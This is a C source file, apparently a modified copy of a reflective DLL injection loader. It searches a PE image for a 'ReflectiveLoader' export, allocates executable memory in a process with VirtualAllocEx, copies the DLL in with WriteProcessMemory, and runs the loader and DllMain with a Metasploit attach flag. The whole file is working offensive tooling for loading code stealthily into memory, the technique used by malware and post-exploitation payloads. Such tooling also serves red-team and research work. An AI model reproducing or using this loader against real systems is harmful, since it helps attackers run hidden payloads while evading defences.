#include "LoadLibraryR.h"
#include <stdio.h>
#include "../rdi_dll/ReflectiveLoader.h"

// Offset search
DWORD Rva2Offset( DWORD dwRva, UINT_PTR uiBaseAddress )
{    
	WORD wIndex                          = 0;
	PIMAGE_SECTION_HEADER pSectionHeader = NULL;
	PIMAGE_NT_HEADERS pNtHeaders         = NULL;
	
	pNtHeaders = (PIMAGE_NT_HEADERS)(uiBaseAddress + ((PIMAGE_DOS_HEADER)uiBaseAddress)->e_lfanew);

	pSectionHeader = (PIMAGE_SECTION_HEADER)((UINT_PTR)(&pNtHeaders->OptionalHeader) + pNtHeaders->FileHeader.SizeOfOptionalHeader);

    if( dwRva < pSectionHeader[0].PointerToRawData )
        return dwRva;

    for( wIndex=0 ; wIndex < pNtHeaders->FileHeader.NumberOfSections ; wIndex++ )
    {   
        if( dwRva >= pSectionHeader[wIndex].VirtualAddress && dwRva < (pSectionHeader[wIndex].VirtualAddress + pSectionHeader[wIndex].SizeOfRawData) )           
           return ( dwRva - pSectionHeader[wIndex].VirtualAddress + pSectionHeader[wIndex].PointerToRawData );
    }
    
    return 0;
}

// Search offset to out reflective dll
DWORD GetReflectiveLoaderOffset( VOID * lpReflectiveDllBuffer ) {
	LOGGING("[*] Searching for \"ReflectiveLoader\" exports...\n");
	
	UINT_PTR uiBaseAddress   = 0;
	UINT_PTR uiExportDir     = 0;
	UINT_PTR uiNameArray     = 0;
	UINT_PTR uiAddressArray  = 0;
	UINT_PTR uiNameOrdinals  = 0;
	DWORD dwCounter          = 0;

#ifdef WINDOWS_x86
	DWORD dwCompiledArch = 1;
#else
	DWORD dwCompiledArch = 2;
#endif

	uiBaseAddress = (UINT_PTR)lpReflectiveDllBuffer;

	// offset to NT header
	uiExportDir = uiBaseAddress + ((PIMAGE_DOS_HEADER)uiBaseAddress)->e_lfanew;

	if( ((PIMAGE_NT_HEADERS)uiExportDir)->OptionalHeader.Magic == 0x010B ) // PE32
	{
		if( dwCompiledArch != 1 )
			return 0;
	}
	else if( ((PIMAGE_NT_HEADERS)uiExportDir)->OptionalHeader.Magic == 0x020B ) // PE64
	{
		if( dwCompiledArch != 2 )
			return 0;
	}
	else
	{
		return 0;
	}

	// Information about exports
	// uiNameArray = the address of the modules export directory entry
	uiNameArray = (UINT_PTR)&((PIMAGE_NT_HEADERS)uiExportDir)->OptionalHeader.DataDirectory[ IMAGE_DIRECTORY_ENTRY_EXPORT ];

	// get the File Offset of the export directory
	uiExportDir = uiBaseAddress + Rva2Offset( ((PIMAGE_DATA_DIRECTORY)uiNameArray)->VirtualAddress, uiBaseAddress );

	// get the File Offset for the array of name pointers
	uiNameArray = uiBaseAddress + Rva2Offset( ((PIMAGE_EXPORT_DIRECTORY )uiExportDir)->AddressOfNames, uiBaseAddress );

	// get the File Offset for the array of addresses
	uiAddressArray = uiBaseAddress + Rva2Offset( ((PIMAGE_EXPORT_DIRECTORY )uiExportDir)->AddressOfFunctions, uiBaseAddress );

	// get the File Offset for the array of name ordinals
	uiNameOrdinals = uiBaseAddress + Rva2Offset( ((PIMAGE_EXPORT_DIRECTORY )uiExportDir)->AddressOfNameOrdinals, uiBaseAddress );	

	// get a counter for the number of exported functions...
	dwCounter = ((PIMAGE_EXPORT_DIRECTORY )uiExportDir)->NumberOfNames;

	// Looking for ReflectiveLoader
	while( dwCounter-- )
	{
		// 
		char * cpExportedFunctionName = (char *)(uiBaseAddress + Rva2Offset( DEREF_32( uiNameArray ), uiBaseAddress ));
		if( strstr( cpExportedFunctionName, ReflectiveLoaderNameStr ) != NULL )
		{
			// get the File Offset for the array of addresses
			uiAddressArray = uiBaseAddress + Rva2Offset( ((PIMAGE_EXPORT_DIRECTORY )uiExportDir)->AddressOfFunctions, uiBaseAddress );	
	
			// use the functions name ordinal as an index into the array of name pointers
			uiAddressArray += ( DEREF_16( uiNameOrdinals ) * sizeof(DWORD) );

			// return the File Offset to the ReflectiveLoader() functions code...
			return Rva2Offset( DEREF_32( uiAddressArray ), uiBaseAddress );
		}
		// get the next exported function name
		uiNameArray += sizeof(DWORD);

		// get the next exported function name ordinal
		uiNameOrdinals += sizeof(WORD);
	}

	// if ReflectiveLoader name not found then looking for "0" ordinal
	uiNameOrdinals = uiBaseAddress + Rva2Offset( ((PIMAGE_EXPORT_DIRECTORY )uiExportDir)->AddressOfNameOrdinals, uiBaseAddress );
	uiAddressArray = uiBaseAddress + Rva2Offset( ((PIMAGE_EXPORT_DIRECTORY )uiExportDir)->AddressOfFunctions, uiBaseAddress );

	return Rva2Offset( DEREF_32( uiAddressArray ), uiBaseAddress );

	return 0;
}

// Not used here
// HMODULE WINAPI LoadLibraryR( LPVOID lpBuffer, DWORD dwLength ) {
// 	HMODULE hResult                    = NULL;
// 	DWORD dwReflectiveLoaderOffset     = 0;
// 	DWORD dwOldProtect1                = 0;
// 	DWORD dwOldProtect2                = 0;
// 	REFLECTIVELOADER pReflectiveLoader = NULL;
// 	DLLMAIN pDllMain                   = NULL;

// 	if( lpBuffer == NULL || dwLength == 0 )
// 		return NULL;
// /* 
// 	__try
// 	{ */
// 		// check if the library has a ReflectiveLoader...
// 		dwReflectiveLoaderOffset = GetReflectiveLoaderOffset( lpBuffer );
// 		if( dwReflectiveLoaderOffset != 0 )
// 		{
// 			pReflectiveLoader = (REFLECTIVELOADER)((UINT_PTR)lpBuffer + dwReflectiveLoaderOffset);

// 			// we must VirtualProtect the buffer to RWX so we can execute the ReflectiveLoader...
// 			// this assumes lpBuffer is the base address of the region of pages and dwLength the size of the region
// 			if( VirtualProtect( lpBuffer, dwLength, PAGE_EXECUTE_READWRITE, &dwOldProtect1 ) )
// 			{
// 				// call the librarys ReflectiveLoader...
// 				pDllMain = (DLLMAIN)pReflectiveLoader();
// 				if( pDllMain != NULL )
// 				{
// 					// call the loaded librarys DllMain to get its HMODULE
// 					if( !pDllMain( NULL, DLL_QUERY_HMODULE, &hResult ) )	
// 						hResult = NULL;
// 				}
// 				// revert to the previous protection flags...
// 				VirtualProtect( lpBuffer, dwLength, dwOldProtect1, &dwOldProtect2 );
// 			}
// 		}
// /* 	}
// 	__except( EXCEPTION_EXECUTE_HANDLER )
// 	{
// 		hResult = NULL;
// 	} */

// 	return hResult;
// }


HANDLE WINAPI LoadRemoteLibraryR( HANDLE hProcess, LPVOID lpBuffer, DWORD dwLength, LPVOID lpParameter ) {
	BOOL bSuccess                             = FALSE;
	LPVOID lpRemoteLibraryBuffer              = NULL;
	LPTHREAD_START_ROUTINE lpReflectiveLoader = NULL;
	HANDLE hThread                            = NULL;
	DWORD dwReflectiveLoaderOffset            = 0;
	DWORD dwThreadId                          = 0;

// try catch block is unavailable in mingw
/* 	__try
	{ */
		do
		{
			LOGGING("[*] Current process handler: %p\r\n", hProcess);
			LOGGING("[*] DLL buffer address: %p\r\n", lpBuffer);
			LOGGING("[*] DLL buffer length: %d\r\n", dwLength);
			LOGGING("[*] Buffer data starts with: %s\n", (char*) (lpBuffer));
			
			if( !hProcess  || !lpBuffer || !dwLength ){
				LOGGING("%s", "[-] Something not found :(\n");
				break;
			}

			// Looking for ReflectiveLoader
			dwReflectiveLoaderOffset = GetReflectiveLoaderOffset( lpBuffer );
			if( !dwReflectiveLoaderOffset ){
				LOGGING("[-] ReflectiveLoader not found\n");
				break;
			}
			
			LOGGING("[*] Found ReflectiveLoader, offset: %d\n", dwReflectiveLoaderOffset);
			// alloc memory (RWX) in the host process for the image...
			lpRemoteLibraryBuffer = VirtualAllocEx( hProcess, NULL, dwLength, MEM_RESERVE|MEM_COMMIT, PAGE_EXECUTE_READWRITE );
			if( !lpRemoteLibraryBuffer ){
				LOGGING("[-] Can't allocate memory for DLL\n");
				break;
			}

			// write the image into the host process...
			if( !WriteProcessMemory( hProcess, lpRemoteLibraryBuffer, lpBuffer, dwLength, NULL ) ){
				LOGGING("[-] Can't write dll buffer to new memory");
				break;
			}

			// add the offset to ReflectiveLoader() to the remote library address...
			lpReflectiveLoader = (LPTHREAD_START_ROUTINE)( (ULONG_PTR)lpRemoteLibraryBuffer + dwReflectiveLoaderOffset );

			// create a remote thread in the host process to call the ReflectiveLoader!
			// hThread = CreateRemoteThread( hProcess, NULL, 1024*1024, lpReflectiveLoader, lpParameter, (DWORD)NULL, &dwThreadId );
			// hThread = CreateThread(NULL, 1024*1024, lpReflectiveLoader, lpParameter, (DWORD)NULL, &dwThreadId );

			// Using current thread instead CreateRemoteThread
			ULONG_PTR pDllMain = ((ULONG_PTR (*)(LPVOID))((BYTE*)lpReflectiveLoader))(lpParameter);
			((DLLMAIN)pDllMain)( (HINSTANCE)pDllMain, DLL_METASPLOIT_ATTACH, lpParameter );

		} while( 0 );
/* 
	} 
 	__except( EXCEPTION_EXECUTE_HANDLER )
	{ 
		hThread = NULL;
 	} */

	return hThread;
}
